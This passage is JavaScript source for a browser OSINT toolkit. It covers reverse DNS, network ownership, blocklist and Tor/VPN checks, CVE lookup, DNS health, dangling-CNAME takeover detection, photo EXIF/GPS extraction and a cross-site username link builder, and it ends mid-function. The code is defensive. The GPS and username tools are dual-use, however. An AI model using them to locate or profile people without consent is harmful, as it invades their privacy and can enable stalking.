/* KRYPTIK OSINT tools, part three: IP and network, research, DNS health, dangling DNS and photo metadata.
   Free public sources and local utilities. No KRYPTIK server. */
(function () {
  "use strict";
  var G = window, esc = G.Charts.esc, T = {};
  function U() { return G.Osint2.u; }
  function H() { return G.Osint.h; }
  function ip4(s) { return /^(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)$/.test(s); }
  function toInt(ip) { var p = ip.split(".").map(Number); return ((p[0] << 24) >>> 0) + (p[1] << 16) + (p[2] << 8) + p[3]; }
  function fromInt(n) { return [n >>> 24, (n >>> 16) & 255, (n >>> 8) & 255, n & 255].join("."); }
  function inCidr(ip, c) { var a = c.split("/"), b = +a[1], mask = b === 0 ? 0 : (~((1 << (32 - b)) - 1)) >>> 0; return ((toInt(ip) & mask) >>> 0) === ((toInt(a[0]) & mask) >>> 0); }
  function sev(s) { return '<span class="sev ' + s[0] + '">' + esc(s[1]) + "</span>"; }
  function getJson(url, ms) { return H().timed(url, ms || 15000).then(function (r) { if (!r.ok) throw 0; return r.json(); }); }

  /* ---------- IP and network ---------- */
  T.rdns = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.area("t", "IP addresses", "One IPv4 address per line", '<button class="btn pri" data-go type="button">Look up names</button>', "Finds the hostname an address announces (its PTR record). Useful for spotting mail servers, scanners and cloud hosts.");
    function go() {
      var ips = (body.querySelector("#t").value.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) || []).filter(ip4).filter(function (x, i, a) { return a.indexOf(x) === i; }).slice(0, 60);
      if (!ips.length) return out.innerHTML = u.card("Reverse DNS", '<div class="empty">Enter at least one IPv4 address.</div>');
      out.innerHTML = u.card("Reverse DNS", '<p class="muted">Asking…</p>');
      H().pool(ips, 8, function (ip) { return u.dnsRaw(ip.split(".").reverse().join(".") + ".in-addr.arpa", "PTR").then(function (j) { return ((j && j.Answer) || []).filter(function (a) { return a.type === 12; }).map(function (a) { return a.data.replace(/\.$/, ""); }); }); }).then(function (r) {
        out.innerHTML = u.card(ips.length + " addresses", ips.map(function (ip, i) { return '<div class="rule"><a class="mono" href="#/lookup/' + esc(ip) + '">' + esc(ip) + '</a><span class="muted" style="word-break:break-all;max-width:65%;text-align:right">' + esc((r[i] || []).join(", ") || "no name set") + "</span></div>"; }).join(""));
      });
    }
    body.querySelector("[data-go]").onclick = go; if (pre) { body.querySelector("#t").value = pre; go(); }
  };
  T.asn = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.fld("t", "IP address or AS number", "8.8.8.8 or AS15169", "Look up network", "Uses RIPEstat. Shows who owns the network, the address range it sits in, and the abuse contact for reporting.");
    u.run(body, pre, function (v) {
      v = String(v).trim().toUpperCase(); var isAs = /^AS?\d+$/.test(v), res = isAs ? "AS" + v.replace(/\D/g, "") : v.toLowerCase();
      if (!isAs && !ip4(res)) return out.innerHTML = u.card("Network", '<div class="empty">Enter an IPv4 address or an AS number such as AS15169.</div>');
      out.innerHTML = u.card("Network", '<p class="muted">Asking RIPEstat…</p>');
      var R = "https://stat.ripe.net/data/";
      var first = isAs ? Promise.resolve({ asn: res.slice(2), prefix: "" }) : getJson(R + "network-info/data.json?resource=" + res).then(function (j) { var d = j.data || {}; return { asn: (d.asns || [])[0] || "", prefix: d.prefix || "" }; });
      first.then(function (n) {
        if (!n.asn) return out.innerHTML = u.card("Network", '<p class="muted">No network announces that address right now.</p>');
        return Promise.all([getJson(R + "as-overview/data.json?resource=AS" + n.asn), getJson(R + "announced-prefixes/data.json?resource=AS" + n.asn).catch(function () { return null; }), isAs ? null : getJson(R + "abuse-contact-finder/data.json?resource=" + res).catch(function () { return null; })]).then(function (r) {
          var ov = r[0].data || {}, pf = r[1] && r[1].data ? r[1].data.prefixes || [] : [], ab = r[2] && r[2].data ? (r[2].data.abuse_contacts || []) : [];
          var v4 = pf.filter(function (p) { return p.prefix.indexOf(":") < 0; });
          out.innerHTML = u.card("AS" + esc(n.asn), u.kv([["Holder", ov.holder || ""], ["Announced now", ov.announced ? "yes" : "no"], ["Address range", n.prefix], ["Abuse contact", ab.join(", ")], ["IPv4 prefixes announced", v4.length], ["IPv6 prefixes announced", pf.length - v4.length]]), "RIPEstat") +
            (v4.length ? u.card("IPv4 ranges this network announces", '<div class="tags">' + v4.slice(0, 80).map(function (p) { return '<span class="pill mono">' + esc(p.prefix) + "</span>"; }).join("") + "</div>" + (v4.length > 80 ? '<p class="muted">Showing 80 of ' + v4.length + ".</p>" : "")) : "");
        });
      }).catch(function () { out.innerHTML = u.card("Network", '<p class="muted">RIPEstat did not answer. Try again in a minute.</p>'); });
    });
  };
  var DNSBL = [["bl.spamcop.net", "SpamCop"], ["dnsbl.dronebl.org", "DroneBL"], ["psbl.surriel.com", "Passive Spam Block List"], ["all.s5h.net", "s5h.net"], ["dnsbl-1.uceprotect.net", "UCEPROTECT level 1"]];
  T.dnsbl = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.fld("t", "IP address", "203.0.113.5", "Check blocklists", "Checks five public email blocklists. Spamhaus is not included because it refuses lookups through shared public DNS. A listing does not mean the address is malicious today.");
    u.run(body, pre, function (v) {
      v = String(v).trim(); if (!ip4(v)) return out.innerHTML = u.card("Blocklists", '<div class="empty">Enter an IPv4 address.</div>');
      out.innerHTML = u.card("Blocklists", '<p class="muted">Checking five lists…</p>'); var rev = v.split(".").reverse().join(".");
      H().pool(DNSBL, 5, function (z) { return u.dnsRaw(rev + "." + z[0], "A").then(function (j) { var a = ((j && j.Answer) || []).filter(function (x) { return x.type === 1 && /^127\./.test(x.data); }); return { ok: !!j, listed: a.length > 0, code: a[0] && a[0].data }; }); }).then(function (r) {
        var n = r.filter(function (x) { return x && x.listed; }).length;
        out.innerHTML = u.card(n ? "Listed on " + n + " of " + DNSBL.length : "Not listed on any of " + DNSBL.length, DNSBL.map(function (z, i) { var x = r[i] || {}; return '<div class="rule"><b>' + z[1] + "</b>" + (x.ok === false ? '<span class="muted">no answer</span>' : x.listed ? sev(["critical", "listed"]) : '<span class="muted">clean</span>') + "</div>"; }).join("") + '<p style="margin-top:10px"><a class="btn" target="_blank" rel="noopener noreferrer" href="https://check.spamhaus.org/results/?query=' + encodeURIComponent(v) + '">Check Spamhaus yourself</a> <a class="btn" href="#/lookup/' + esc(v) + '">Full lookup</a></p>');
      });
    });
  };
  T.netcheck = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.area("t", "IP addresses", "One IPv4 address per line", '<button class="btn pri" data-go type="button">Check addresses</button>', "Tells you which of your addresses are Tor exit or entry nodes, commercial VPN servers (NordVPN, Mullvad, Proton, Surfshark, Private Internet Access), Apple iCloud Private Relay, or belong to AWS, Google Cloud, Oracle, DigitalOcean, Fastly or Cloudflare. IPv4 only. The lists refresh with each data update.");
    function go() {
      var ips = (body.querySelector("#t").value.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) || []).filter(ip4).filter(function (x, i, a) { return a.indexOf(x) === i; }).slice(0, 200);
      if (!ips.length) return out.innerHTML = u.card("Network check", '<div class="empty">Enter at least one IPv4 address.</div>');
      out.innerHTML = u.card("Network check", '<p class="muted">Loading the range lists…</p>');
      fetch("data/netintel.json", { cache: "no-cache" }).then(function (r) { if (!r.ok) throw 0; return r.json(); }).then(function (N) {
        var tor = {}; (N.tor || []).forEach(function (x) { tor[x] = 1; });
        var rows = ips.map(function (ip) {
          var f = []; if (tor[ip]) f.push(["Tor exit node", "critical"]);
          function hit(list) { return (list || []).some(function (c) { return inCidr(ip, Array.isArray(c) ? c[0] : c); }); }
          if (hit(N.torguard)) f.push(["Tor entry relay", "high"]);
          var VN = { nord: "NordVPN server", mullvad: "Mullvad VPN server", proton: "Proton VPN server", surfshark: "Surfshark VPN server", pia: "Private Internet Access VPN server" };
          Object.keys(N.vpn || {}).forEach(function (k) { if (hit(N.vpn[k])) f.push([VN[k] || k, "medium"]); });
          if (hit(N.icloud)) f.push(["Apple iCloud Private Relay", "low"]);
          var a = (N.aws || []).filter(function (c) { return inCidr(ip, c[0]); })[0]; if (a) f.push(["AWS " + a[1], "low"]);
          var g = (N.gcp || []).filter(function (c) { return inCidr(ip, c[0]); })[0]; if (g) f.push(["Google Cloud " + g[1], "low"]);
          var oc = (N.oracle || []).filter(function (c) { return inCidr(ip, c[0]); })[0]; if (oc) f.push(["Oracle Cloud " + oc[1], "low"]);
          if (hit(N.do)) f.push(["DigitalOcean", "low"]);
          if (hit(N.fastly)) f.push(["Fastly", "low"]);
          if (hit(N.cf)) f.push(["Cloudflare", "low"]);
          return { ip: ip, f: f };
        });
        var hit = rows.filter(function (r) { return r.f.length; }).length;
        out.innerHTML = u.card(hit + " of " + ips.length + " matched", (N.tor && N.tor.length ? "" : '<p class="muted">The Tor exit list is empty in this data update, so Tor results are unavailable.</p>') + rows.map(function (r) { return '<div class="rule"><a class="mono" href="#/lookup/' + esc(r.ip) + '">' + esc(r.ip) + "</a><span>" + (r.f.length ? r.f.map(function (x) { return '<span class="sev ' + x[1] + '" style="margin-left:6px">' + esc(x[0]) + "</span>"; }).join("") : '<span class="muted">no match</span>') + "</span></div>"; }).join(""), "lists updated " + esc((N.updated || "").slice(0, 10)));
      }).catch(function () { out.innerHTML = u.card("Network check", '<p class="muted">The range lists are not available yet. They are built with each data update.</p>'); });
    }
    body.querySelector("[data-go]").onclick = go; if (pre) { body.querySelector("#t").value = pre; go(); }
  };
  T.cidr = function (pre, body, out) {
    var u = U();
    body.innerHTML = '<div class="card"><form data-f class="sub"><label class="sr" for="t">Range</label><input id="t" placeholder="10.20.0.0/22" required><input id="c" placeholder="Is this IP inside? (optional)"><button class="btn pri" type="submit">Calculate</button></form><p class="muted">IPv4 only. Works out the first and last address and how many addresses the range holds.</p></div>';
    u.run(body, pre, function (v) {
      v = String(v).trim(); var m = /^((?:\d{1,3}\.){3}\d{1,3})\/(\d{1,2})$/.exec(v);
      if (!m || !ip4(m[1]) || +m[2] > 32) return out.innerHTML = u.card("Range", '<div class="empty">Enter a range like 10.20.0.0/22.</div>');
      var b = +m[2], size = Math.pow(2, 32 - b), net = b === 0 ? 0 : (toInt(m[1]) & ((~((1 << (32 - b)) - 1)) >>> 0)) >>> 0, last = net + size - 1, chk = (body.querySelector("#c").value || "").trim();
      out.innerHTML = u.card(esc(fromInt(net) + "/" + b), u.kv([["First address", fromInt(net)], ["Last address", fromInt(last)], ["Addresses in the range", size.toLocaleString()], ["Usable hosts", size > 2 ? (size - 2).toLocaleString() : size.toLocaleString()], ["Subnet mask", fromInt(b === 0 ? 0 : (~((1 << (32 - b)) - 1)) >>> 0)], ["Private range", /^(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.)/.test(fromInt(net)) ? "yes" : "no"], chk ? ["Is " + chk + " inside", ip4(chk) ? (inCidr(chk, fromInt(net) + "/" + b) ? "yes" : "no") : "not a valid IPv4 address"] : ["", ""]]));
    });
  };

  /* ---------- research ---------- */
  T.cve = function (pre, body, out, ctx) {
    var u = U();
    body.innerHTML = u.fld("t", "CVE ID", "CVE-2021-44228", "Look up", "Combines the US National Vulnerability Database, the FIRST exploit-prediction score and CISA's exploited list.");
    u.run(body, pre, function (v) {
      var id = String(v).trim().toUpperCase(); if (!/^CVE-\d{4}-\d{4,}$/.test(id)) return out.innerHTML = u.card("CVE", '<div class="empty">Enter an ID like CVE-2021-44228.</div>');
      out.innerHTML = u.card(esc(id), '<p class="muted">Asking the NVD and FIRST…</p>');
      Promise.all([getJson("https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=" + id, 20000).catch(function () { return null; }), getJson("https://api.first.org/data/v1/epss?cve=" + id).catch(function () { return null; })]).then(function (r) {
        var c = r[0] && r[0].vulnerabilities && r[0].vulnerabilities[0] ? r[0].vulnerabilities[0].cve : null, e = r[1] && r[1].data && r[1].data[0], kev = ((ctx && ctx.D && ctx.D.kev) || []).filter(function (k) { return k.id === id; })[0];
        if (!c && !e && !kev) return out.innerHTML = u.card(esc(id), '<p class="muted">No record found. The ID may be reserved, brand new, or a typo.</p>');
        var d = c ? (c.descriptions || []).filter(function (x) { return x.lang === "en"; })[0] : null, m = c && c.metrics ? (c.metrics.cvssMetricV31 || c.metrics.cvssMetricV40 || c.metrics.cvssMetricV30 || [])[0] : null, cv = m ? m.cvssData : null;
        var sv = cv ? String(cv.baseSeverity || "").toLowerCase() : "", cwe = c && c.weaknesses && c.weaknesses[0] ? c.weaknesses[0].description[0].value : "";
        out.innerHTML = u.card(esc(id), (cv ? '<p><span class="sev ' + (sv === "critical" ? "critical" : sv === "high" ? "high" : sv === "medium" ? "medium" : "low") + '">' + esc(sv) + " " + cv.baseScore + "</span> " + esc(cv.vectorString || "") + "</p>" : "") + (d ? "<p>" + esc(d.value) + "</p>" : '<p class="muted">The NVD description is not available right now.</p>') +
          u.kv([["Published", c ? (c.published || "").slice(0, 10) : ""], ["Last modified", c ? (c.lastModified || "").slice(0, 10) : ""], ["Weakness", cwe], ["Exploit probability (30 days)", e ? (e.epss * 100).toFixed(2) + " percent, higher than " + (e.percentile * 100).toFixed(0) + " percent of all CVEs" : "not scored"], ["CISA exploited list", kev ? "Yes, added " + kev.added + (kev.ransom ? ", used in ransomware" : "") : "Not on the list"]]) +
          (kev ? '<p style="margin-top:10px"><a class="btn pri" href="#/vulns/' + esc(id) + '">Open fix plan in KRYPTIK</a></p>' : "")) +
          (c && c.references && c.references.length ? u.card("References", c.references.slice(0, 10).map(function (x) { return '<div class="rule"><a href="' + esc(/^https?:/.test(x.url) ? x.url : "#") + '" target="_blank" rel="noopener noreferrer" style="word-break:break-all">' + esc(x.url) + "</a></div>"; }).join(""), c.references.length + " total") : "");
      });
    });
  };
  T.wayback = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.fld("t", "Domain", "example.com", "Show history", "Uses the Internet Archive. Shows the first saved copy of the site each year, so you can see what it used to be.");
    u.run(body, pre, function (v) {
      var d = H().cleanDomain(v); if (!d) return out.innerHTML = u.card("History", '<div class="empty">Enter a domain like example.com.</div>');
      out.innerHTML = u.card("History", '<p class="muted">Asking the Internet Archive…</p>');
      var cy = new Date().getFullYear(), yrs = [2000, 2008, 2014, 2019, 2023, cy].filter(function (y, i, a) { return y <= cy && a.indexOf(y) === i; });
      H().pool(yrs, 6, function (y) { return getJson("https://archive.org/wayback/available?url=" + encodeURIComponent(d) + "&timestamp=" + y + "0101", 9000).then(function (j) { var c = j.archived_snapshots && j.archived_snapshots.closest; return c && c.available ? { y: y, ts: c.timestamp, url: c.url.replace(/^http:/, "https:") } : null; }); }).then(function (r) {
        var seen = {}, snaps = r.filter(Boolean).filter(function (s) { if (seen[s.ts]) return false; seen[s.ts] = 1; return true; });
        out.innerHTML = u.card(snaps.length ? "First saved " + snaps[0].ts.slice(0, 4) + ", " + snaps.length + " snapshots across the years" : "No saved copies found", (snaps.length ? snaps.map(function (s) { return '<div class="rule"><b>' + s.ts.slice(0, 4) + '</b><span class="muted">' + s.ts.slice(0, 4) + "-" + s.ts.slice(4, 6) + "-" + s.ts.slice(6, 8) + '</span><a class="btn" target="_blank" rel="noopener noreferrer" href="' + esc(s.url) + '">View</a></div>'; }).join("") : '<p class="muted">The archive has no copy of this domain.</p>') + '<p style="margin-top:10px"><a class="btn" target="_blank" rel="noopener noreferrer" href="https://web.archive.org/web/*/' + encodeURIComponent(d) + '">Open the full calendar</a></p>');
      });
    });
  };

  /* ---------- DNS health and dangling DNS ---------- */
  T.dnssec = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.fld("t", "Domain", "yourcompany.com", "Check DNS health", "Checks the basics that keep a domain from being hijacked or misdirected.");
    u.run(body, pre, function (v) {
      var d = H().cleanDomain(v); if (!d) return out.innerHTML = u.card("DNS health", '<div class="empty">Enter a domain like example.com.</div>');
      out.innerHTML = u.card("DNS health", '<p class="muted">Checking…</p>');
      var rnd = "kryptik-" + Math.random().toString(36).slice(2, 9);
      Promise.all([u.dnsRaw(d, "DS"), u.dnsRaw(d, "A"), u.dnsRaw(d, "NS"), u.dnsRaw(d, "CAA"), u.dnsRaw(d, "SOA"), u.dnsRaw(rnd + "." + d, "A")]).then(function (r) {
        if (r[1] && r[1].Status === 3) return out.innerHTML = u.card("DNS health for " + esc(d), '<p><span class="sev high">does not exist</span> This domain is not registered or has no DNS records.</p>');
        var has = function (j, t) { return ((j && j.Answer) || []).filter(function (a) { return a.type === t; }); }, ds = has(r[0], 43), ns = has(r[2], 2), caa = has(r[3], 257), soa = has(r[4], 6)[0], wild = has(r[5], 1).length > 0;
        var rows = [
          ["DNSSEC", ds.length ? (r[1] && r[1].AD ? "good" : "partial") : "missing", ds.length ? (r[1] && r[1].AD ? "Signed and validated." : "A DS record exists but validation did not pass. Check the keys.") : "The zone is not signed, so forged answers are possible."],
          ["Name servers", ns.length >= 2 ? "good" : "weak", ns.length + " listed" + (ns.length < 2 ? ". Use at least two, on different networks." : ".")],
          ["CAA records", caa.length ? "good" : "missing", caa.length ? "Limits who may issue certificates." : "Anyone may be asked to issue a certificate. Add CAA to restrict it."],
          ["Wildcard DNS", wild ? "note" : "good", wild ? "Random names resolve. This hides typos and can hide takeovers." : "Random names do not resolve."]
        ];
        out.innerHTML = u.card("DNS health for " + esc(d), rows.map(function (x) { return '<div class="rule"><b>' + x[0] + '</b><span class="sev ' + (x[1] === "good" ? "low" : x[1] === "note" ? "medium" : "high") + '">' + x[1] + '</span><span class="muted" style="flex:1 1 100%;order:3;font-weight:400">' + esc(x[2]) + "</span></div>"; }).join("") + (soa ? '<div class="rule"><b>Zone contact</b><span class="muted">' + esc(String(soa.data).split(" ").slice(0, 2).join(" ")) + "</span></div>" : ""));
      });
    });
  };
  var TAKE = ["github.io", "herokuapp.com", "herokudns.com", "azurewebsites.net", "cloudapp.net", "trafficmanager.net", "blob.core.windows.net", "cloudfront.net", "s3.amazonaws.com", "s3-website", "elasticbeanstalk.com", "wordpress.com", "shopify.com", "myshopify.com", "fastly.net", "pantheonsite.io", "zendesk.com", "readme.io", "ghost.io", "surge.sh", "netlify.app", "bitbucket.io", "unbouncepages.com", "helpscoutdocs.com", "cargocollective.com", "statuspage.io", "uservoice.com", "webflow.io", "tumblr.com"];
  T.dangling = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.area("t", "Hostnames", "One hostname per line, such as the output of the Subdomains tool", '<button class="btn pri" data-go type="button">Check for takeovers</button>', "Looks for names that point at a service that no longer exists, which an attacker could register and use to impersonate you. Only check names you own.");
    function go() {
      var hs = body.querySelector("#t").value.split(/\s+/).map(function (x) { return x.trim().toLowerCase().replace(/\.$/, ""); }).filter(function (x) { return /^([a-z0-9_-]+\.)+[a-z]{2,}$/.test(x); }).filter(function (x, i, a) { return a.indexOf(x) === i; }).slice(0, 80);
      if (!hs.length) return out.innerHTML = u.card("Takeover check", '<div class="empty">Enter at least one hostname.</div>');
      out.innerHTML = u.card("Takeover check", '<p class="muted">Checking ' + hs.length + " names…</p>");
      H().pool(hs, 6, function (h) {
        return u.dnsRaw(h, "CNAME").then(function (j) {
          var c = ((j && j.Answer) || []).filter(function (a) { return a.type === 5; })[0]; if (!c) return { h: h, s: "ok", n: "No CNAME" };
          var t = c.data.replace(/\.$/, ""); return u.dnsRaw(t, "A").then(function (k) { var gone = k && k.Status === 3, svc = TAKE.filter(function (x) { return t.indexOf(x) >= 0; })[0]; return gone ? { h: h, s: "high", n: "Points to " + t + ", which does not exist. Remove the record or reclaim the service." } : svc ? { h: h, s: "medium", n: "Points to " + t + " (" + svc + "). Confirm that account is still yours." } : { h: h, s: "ok", n: "Points to " + t }; });
        });
      }).then(function (r) {
        var bad = r.filter(function (x) { return x && x.s !== "ok"; }).sort(function (a, b) { return a.s < b.s ? -1 : 1; });
        out.innerHTML = u.card(bad.length ? bad.length + " to review" : "Nothing risky found", (bad.length ? bad : r.filter(Boolean).slice(0, 15)).map(function (x) { return '<div class="rule"><b style="word-break:break-all">' + esc(x.h) + "</b>" + (x.s === "ok" ? '<span class="muted">fine</span>' : '<span class="sev ' + (x.s === "high" ? "critical" : "medium") + '">' + (x.s === "high" ? "dangling" : "check") + "</span>") + '<span class="muted" style="flex:1 1 100%;order:3;font-weight:400">' + esc(x.n) + "</span></div>"; }).join(""));
      });
    }
    body.querySelector("[data-go]").onclick = go; if (pre) { body.querySelector("#t").value = pre; go(); }
  };

  /* ---------- photo metadata ---------- */
  function parseExif(buf) {
    var v = new DataView(buf); if (v.byteLength < 4 || v.getUint16(0) !== 0xFFD8) return null; var off = 2;
    while (off + 4 < v.byteLength) { var m = v.getUint16(off); if ((m & 0xFF00) !== 0xFF00) break; var len = v.getUint16(off + 2); if (m === 0xFFE1 && v.getUint32(off + 4) === 0x45786966) return tiff(v, off + 10); off += 2 + len; }
    return {};
  }
  function tiff(v, s) {
    var le = v.getUint16(s) === 0x4949, u16 = function (o) { return v.getUint16(o, le); }, u32 = function (o) { return v.getUint32(o, le); }, SZ = { 1: 1, 2: 1, 3: 2, 4: 4, 5: 8, 7: 1, 9: 4, 10: 8 };
    function val(t, c, o) {
      if (t === 2) { var s2 = ""; for (var i = 0; i < c - 1; i++) s2 += String.fromCharCode(v.getUint8(o + i)); return s2.trim(); }
      var a = []; for (var k = 0; k < Math.min(c, 8); k++) { if (t === 3) a.push(u16(o + k * 2)); else if (t === 4) a.push(u32(o + k * 4)); else if (t === 5) { var d = u32(o + k * 8 + 4); a.push(d ? u32(o + k * 8) / d : 0); } else if (t === 1 || t === 7) a.push(v.getUint8(o + k)); }
      return a.length === 1 ? a[0] : a;
    }
    function ifd(o) { var st = {}, n = u16(o); for (var i = 0; i < n; i++) { var e = o + 2 + i * 12, tag = u16(e), t = u16(e + 2), c = u32(e + 4), sz = (SZ[t] || 1) * c, vo = sz > 4 ? s + u32(e + 8) : e + 8; try { st[tag] = val(t, c, vo); } catch (x) { } } return st; }
    var i0 = ifd(s + u32(s + 4)), ex = i0[0x8769] ? ifd(s + i0[0x8769]) : {}, gp = i0[0x8825] ? ifd(s + i0[0x8825]) : {};
    function dec(a, ref) { if (!Array.isArray(a) || a.length < 3) return null; var d = a[0] + a[1] / 60 + a[2] / 3600; return (ref === "S" || ref === "W") ? -d : d; }
    return { make: i0[0x010F], model: i0[0x0110], software: i0[0x0131], date: ex[0x9003] || i0[0x0132], lens: ex[0xA434], iso: ex[0x8827], lat: dec(gp[2], gp[1]), lon: dec(gp[4], gp[3]), alt: gp[6] };
  }
  T.exif = function (pre, body, out) {
    var u = U();
    body.innerHTML = '<div class="card"><label class="btn pri" style="cursor:pointer">Choose a photo<input id="f" type="file" accept="image/jpeg" style="display:none"></label><p class="muted" style="margin-top:8px">Reads the hidden details inside a JPEG photo: camera, date and often the exact GPS location. The photo stays in your browser and is never uploaded. Phones usually add location unless you turn it off.</p></div>';
    body.querySelector("#f").onchange = function (e) {
      var f = e.target.files[0]; if (!f) return; out.innerHTML = u.card(esc(f.name), '<p class="muted">Reading…</p>');
      f.arrayBuffer().then(function (b) {
        var x = parseExif(b); if (x === null) return out.innerHTML = u.card(esc(f.name), '<div class="empty">That is not a JPEG photo. PNG, HEIC and screenshots usually carry no location data.</div>');
        var has = x.lat != null && x.lon != null;
        out.innerHTML = u.card(esc(f.name), (has ? '<p><span class="sev critical">location found</span> This photo reveals where it was taken.</p>' : '<p><span class="sev low">no location</span> No GPS data in this file.</p>') + u.kv([["Camera", [x.make, x.model].filter(Boolean).join(" ")], ["Taken", x.date], ["Software", x.software], ["Lens", x.lens], ["ISO", x.iso], ["Latitude", has ? x.lat.toFixed(6) : ""], ["Longitude", has ? x.lon.toFixed(6) : ""], ["Altitude (m)", x.alt != null ? (Array.isArray(x.alt) ? x.alt[0] : x.alt) : ""]]) +
          (has ? '<p style="margin-top:10px"><a class="btn" target="_blank" rel="noopener noreferrer" href="https://www.openstreetmap.org/?mlat=' + x.lat + "&mlon=" + x.lon + '#map=16/' + x.lat + "/" + x.lon + '">Show on a map</a></p><p class="muted">Before sharing a photo, remove its location data. Taking a screenshot of the photo removes it.</p>' : ""));
      }).catch(function () { out.innerHTML = u.card(esc(f.name), '<p class="muted">That file could not be read.</p>'); });
    };
  };

  /* ---------- detection rules ----------
     Index of the open SigmaHQ rules (Detection Rule License 1.1), rebuilt by the pipeline every day. Only metadata is kept; each row links to
     the rule on GitHub, where the author is credited. */
  var SIG = null, SIGP = null;
  function sigma() {
    if (SIG) return Promise.resolve(SIG);
    return SIGP || (SIGP = fetch("data/sigma.json", { cache: "no-cache" }).then(function (r) { if (!r.ok) throw 0; return r.json(); }).then(function (j) { SIG = j; return j; }).catch(function () { SIGP = null; return null; }));
  }
  // Pure helper, also used by the tests. q: CVE ID, ATT&CK ID (T1059 also matches T1059.001) or words.
  function findRules(rules, q, level) {
    q = String(q || "").trim(); var up = q.toUpperCase(), words = q.toLowerCase().split(/\s+/).filter(Boolean), min = { "": 0, low: 1, medium: 2, high: 3, critical: 4 }[level || ""] || 0, L = { informational: 0, low: 1, medium: 2, high: 3, critical: 4 };
    return rules.filter(function (r) {
      if ((L[r.l] || 0) < min) return false;
      if (/^CVE-\d{4}-\d{4,}$/.test(up)) return r.cv.indexOf(up) >= 0;
      if (/^T\d{4}(\.\d{3})?$/.test(up)) return r.te.some(function (t) { return t === up || t.indexOf(up + ".") === 0; });
      var hay = (r.t + " " + r.d + " " + r.ls + " " + r.a).toLowerCase(); return words.every(function (w) { return hay.indexOf(w) >= 0; });
    });
  }
  T.rules = function (pre, body, out) {
    var u = U();
    body.innerHTML = '<div class="card"><form data-f class="sub"><label class="sr" for="t">Search rules</label><input id="t" placeholder="CVE-2021-44228, T1059.001 or words" autocomplete="off" required><select id="lv" aria-label="Minimum level"><option value="">Any level</option><option value="medium">Medium and up</option><option value="high">High and up</option><option value="critical">Critical only</option></select><button class="btn pri" type="submit">Search</button></form><p class="muted">Searches the open Sigma detection rules from SigmaHQ and its community, refreshed every day. Sigma rules convert to Splunk, Sentinel, Elastic and most other platforms. Each result opens the rule on GitHub.</p></div>';
    u.run(body, pre, function (v) {
      out.innerHTML = u.card("Detection rules", '<p class="muted">Loading the rule index…</p>');
      sigma().then(function (d) {
        if (!d) return out.innerHTML = u.card("Detection rules", '<p class="muted">The rule index is not available yet. It is built with each data update.</p>');
        var l = findRules(d.rules, v, body.querySelector("#lv").value), tag = function (x) { return '<span class="pill">' + esc(x) + "</span>"; };
        out.innerHTML = u.card(l.length + " rule" + (l.length === 1 ? "" : "s") + " for " + esc(String(v).trim()), (l.length ? l.slice(0, 100).map(function (r) {
          return '<div class="rule" style="display:block"><span class="sev ' + (r.l === "critical" ? "critical" : r.l === "high" ? "high" : r.l === "medium" ? "medium" : "low") + '">' + esc(r.l || "n/a") + '</span> <b><a href="' + esc(window.safeUrl(d.base + r.p)) + '" target="_blank" rel="noopener noreferrer">' + esc(r.t) + '</a></b>' +
            '<p class="muted" style="margin:4px 0">' + esc(r.d) + '</p><div class="tags">' + (r.ls ? tag(r.ls) : "") + r.te.slice(0, 4).map(tag).join("") + r.cv.slice(0, 3).map(tag).join("") + '</div><span class="muted">by ' + esc(r.a) + (r.m ? ", updated " + esc(r.m) : "") + "</span></div>";
        }).join("") + (l.length > 100 ? '<p class="muted">Showing the first 100 (highest level first). Narrow the search to see others.</p>' : "") : '<p class="muted">No rule matches. Try a broader word, or an ATT&amp;CK ID like T1059.</p>') +
          '<p class="muted" style="margin-top:10px">Rules from <a href="https://github.com/SigmaHQ/sigma" target="_blank" rel="noopener noreferrer">SigmaHQ</a>, released under the Detection Rule License 1.1, credit to each author. Index updated ' + esc(String(d.updated).slice(0, 10)) + '. Want to add your own rule? Send it to SigmaHQ with a <a href="https://github.com/SigmaHQ/sigma/blob/master/CONTRIBUTING.md" target="_blank" rel="noopener noreferrer">pull request</a>; the maintainers review every rule before it is published.</p>');
      });
    });
  };

  /* ---------- username search ----------
     Builds profile links for a username on hundreds of sites from the open WhatsMyName list (CC BY-SA 4.0, Micah Hoffman and
     contributors). A browser cannot read other sites' replies, so this does NOT confirm an account exists. Links open only on click. */
  var WMN = null, WMNP = null;
  function wmn() {
    if (WMN) return Promise.resolve(WMN);
    return WMNP || (WMNP = H().timed("https://raw.githubusercontent.com/WebBreacher/WhatsMyName/main/wmn-data.json", 20000).then(function (r) { if (!r.ok) throw 0; return r.json(); }).then(function (j) { WMN = j.sites || []; return WMN; }).catch(function () { WMNP = null; return null; }));
  }
  function validUser(v) { return /^[A-Za-z0-9._-]{2,40}$/.test(v); }
  // Pure helper, also used by the tests. Returns [{name, cat, url}] with the username filled in.
  function profileLinks(sites, user) {
    var u = encodeURIComponent(user), seen = {}, out = [];
    (sites || []).forEach(function (s) {
      var tpl = s.uri_pretty || s.uri_check; if (!tpl || String(tpl).indexOf("{account}") < 0) return;
      var url = String(tpl).split("{account}").join(u); if (!/^https?:\/\//i.test(url)) return;
      var k = (s.name || "") + "|" + url; if (seen[k]) return; seen[k] = 1; out.push({ name: String(s.name || ""), cat: String(s.cat || "misc"), url: url });
    });
    return out.sort(function (a, b) { return a.name.toLowerCase() < b.name.toLowerCase() ? -1 : 1; });
  }
  T.username = function (pre, body, out) {
    var u = U();
    body.innerHTML = u.fld("t", "Username", "johndoe", "Build profile links", "Creates profile links for this username on hundreds of sites so you can look through them yourself. It cannot confirm that an account exists, because a browser is not allowed to read other sites. Only look up your own handle or one you have a right to investigate.");
    u.run(body, pre, function (v) {
      v = String(v).trim().replace(/^@/, "");
      if (!validUser(v)) return out.innerHTML = u.card("Username", '<div class="empty">Use 2 to 40 letters, numbers, dots, dashes or underscores. No spaces.</div>');
      out.innerHTML = u.card("Username", '<p class="muted">Loading the site list…</p>');
      wmn().then(function (sites) {
